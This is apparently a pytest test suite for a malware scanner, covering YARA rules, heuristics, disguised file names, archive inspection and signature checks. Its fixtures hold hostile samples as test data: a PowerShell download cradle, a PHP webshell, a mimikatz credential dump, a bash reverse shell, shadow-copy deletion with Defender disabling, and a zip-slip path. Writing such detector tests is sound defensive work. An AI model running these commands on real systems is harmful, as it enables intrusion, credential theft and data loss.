import io
import sys
import zipfile

import pytest

import authenticode
import filetype
import heuristics
import scanner
import threatintel
import yara_engine
from conftest import EICAR_ID


# ------------------------------------------------------------------ YARA
SAMPLES = {
    "eicar": (f"test {EICAR_ID}".encode(), "EICAR_Test_File"),
    "cradle": (b"powershell IEX (New-Object Net.WebClient).DownloadString('http://x.invalid')",
               "PowerShell_Download_Cradle"),
    "ransom": (b"Your files have been encrypted. Pay bitcoin to decrypt.", "Ransom_Note_Strings"),
    "webshell": (b"<?php eval($_POST['c']); ?>", "PHP_Webshell"),
    "mimikatz": ("mimikatz sekurlsa::logonpasswords".encode("utf-16le"), "Credential_Dumper_Mimikatz"),
    "revshell": (b"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "Reverse_Shell_Oneliner"),
    "lnk": (bytes.fromhex("4C0000000114020000") + "powershell".encode("utf-16le"), "Shortcut_Launching_Script"),
}


@pytest.mark.parametrize("name", SAMPLES)
def test_yara_rules_fire(name):
    data, rule = SAMPLES[name]
    assert rule in [m["rule"] for m in yara_engine.match_bytes(data)]


@pytest.mark.parametrize("name", SAMPLES)
def test_builtin_fallback_agrees_with_real_engine(name):
    data, _ = SAMPLES[name]
    builtin = yara_engine._Builtin(yara_engine.RULES_PATH)
    assert {m["rule"] for m in builtin.match_bytes(data)} == {m["rule"] for m in yara_engine.match_bytes(data)}


def test_clean_text_matches_nothing():
    assert yara_engine.match_bytes(b"Meeting notes: buy milk, call Sam.") == []


# -------------------------------------------------------------- verdicts
def test_eicar_identifier_is_blocked_and_quarantined(write, sandbox):
    p = write("readme.txt", f"hello {EICAR_ID}")
    info = scanner.scan(p)
    assert info["decision"]["verdict"] == "block"
    assert "YARA signature" in info["decision"]["layers"]
    assert not p.exists()                                  # moved into the vault
    assert len(list((sandbox / "quarantine").glob("*.vault"))) == 1


def test_known_bad_hash_layer():
    eicar_sha = "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f"
    assert threatintel.lookup(eicar_sha) is not None
    assert threatintel.lookup("0" * 64) is None


def test_clean_file_is_allowed(write):
    info = scanner.scan(write("notes.txt", "Shopping list: apples, bread."))
    assert info["decision"]["verdict"] == "allow"


def test_heuristics_alone_can_warn_but_never_block(write):
    p = write("cleanup.bat", "vssadmin delete shadows /all /quiet\nwbadmin delete catalog -quiet\n"
                             "Set-MpPreference -DisableRealtimeMonitoring $true\n"
                             "certutil -urlcache -f http://x.invalid/a a.exe\n")
    info = scanner.analyze(p)
    assert info["heur_score"] >= 0.9
    assert info["decision"]["verdict"] == "suspicious"    # strong flags, but no AI/signature -> warn only


def test_allowlist_overrides_everything(write):
    import allowlist
    p = write("x.txt", f"{EICAR_ID}")
    allowlist.add(scanner.sha256(p), "x.txt")
    info = scanner.analyze(p)
    assert info["decision"]["verdict"] == "allow" and info["decision"]["trusted"]


def test_combine_never_lowers_ai_score():
    for p in (0.0, 0.3, 0.7, 0.99):
        for h in (0.0, 0.5, 1.0):
            assert scanner.combine(p, h) >= p


def _fake_info(**kw):
    base = {"allowlisted": False, "hash_hit": False, "yara": [], "risk": 0.9, "ml_prob": 0.9,
            "heur_score": 0.0, "signature": None, "children": []}
    base.update(kw)
    return base


def test_signed_code_policy_caps_statistical_block():
    assert scanner.decide(_fake_info())["verdict"] == "block"
    signed = _fake_info(signature={"status": "valid", "signer": "Contoso"})
    d = scanner.decide(signed)
    assert d["verdict"] == "suspicious" and any("signed" in r for r in d["reasons"])
    # ...but definitive evidence still blocks signed files
    assert scanner.decide(_fake_info(signature={"status": "valid"}, yara=["X"]))["verdict"] == "block"


def test_thresholds_change_verdict():
    info = _fake_info(risk=0.6, ml_prob=0.6)
    assert scanner.decide(info, 0.5, 0.8)["verdict"] == "suspicious"
    assert scanner.decide(info, 0.3, 0.55)["verdict"] == "block"
    assert scanner.decide(info, 0.7, 0.9)["verdict"] == "allow"


# ------------------------------------------------------------- file names
def test_double_extension_flagged(write):
    p = write("invoice.pdf.exe", b"MZ" + b"\0" * 200)
    titles = [f["title"] for f in heuristics.analyze(p)["findings"]]
    assert any("Double extension" in t for t in titles)


def test_program_disguised_as_picture(signed_copy):
    p = signed_copy("holiday.jpg")
    ft = filetype.detect(p)
    assert ft["kind"] == "pe"
    assert any("disguised" in f[0] for f in filetype.name_findings(p.name, ft["kind"]))


def test_rtlo_trick():
    assert any("hides its real extension" in f[0]
               for f in filetype.name_findings("invoice\u202egpj.exe", "pe"))


def test_pdf_auto_javascript(write):
    p = write("doc.pdf", b"%PDF-1.7\n1 0 obj << /OpenAction 2 0 R >>\n2 0 obj << /S /JavaScript /JS (app.alert(1)) >>")
    titles = [f["title"] for f in heuristics.analyze(p)["findings"]]
    assert "PDF runs JavaScript automatically" in titles


def test_base64_blob_in_script(write):
    import base64, os
    blob = base64.b64encode(os.urandom(1500)).decode()
    p = write("run.ps1", f"$x = '{blob}'\n")
    assert any("encoded blob" in f["title"] for f in heuristics.analyze(p)["findings"])


# ---------------------------------------------------------------- archives
def test_archive_member_blocks_archive(write):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("docs/readme.txt", "all good")
        z.writestr("../../evil/payload.txt", f"x {EICAR_ID}")     # zip-slip style name
    p = write("bundle.zip", buf.getvalue())
    info = scanner.analyze(p)
    assert info["decision"]["verdict"] == "block"
    assert "Archive inspection" in info["decision"]["layers"]
    assert any(c["file"].endswith("payload.txt") for c in info["children"])
    assert not (p.parent.parent / "evil").exists()


def test_zip_bomb_refused(write):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("zeros.bin", b"\0" * (20 * 1024 * 1024))
    info = scanner.analyze(write("bomb.zip", buf.getvalue()))
    assert any("zip bomb" in f["title"].lower() for f in info["heuristics"]["findings"])
    assert info["children"] == []


# ----------------------------------------------------------- signatures
windows_only = pytest.mark.skipif(sys.platform != "win32", reason="WinVerifyTrust is Windows-only")


@windows_only
def test_signed_program_verifies(signed_copy):
    r = authenticode.check(signed_copy())
    assert r["status"] == "valid" and r["signer"]


@windows_only
def test_tampered_signed_program_detected(signed_copy):
    p = signed_copy("tampered.exe")
    data = bytearray(p.read_bytes())
    data[len(data) // 3] ^= 0xFF                  # flip one byte in the middle of the program
    p.write_bytes(bytes(data))
    assert authenticode.check(p)["status"] == "invalid"
    titles = [f["title"] for f in heuristics.analyze(p)["findings"]]
    assert "Broken digital signature" in titles


# ------------------------------------------------------------------ model
def test_model_scores_a_program(signed_copy):
    if scanner.get_bundle() is None:
        pytest.skip("no model.joblib")
    prob, row = scanner.ml_score(signed_copy())
    assert 0.0 <= prob <= 1.0 and list(row.columns) == scanner.get_bundle()["columns"]
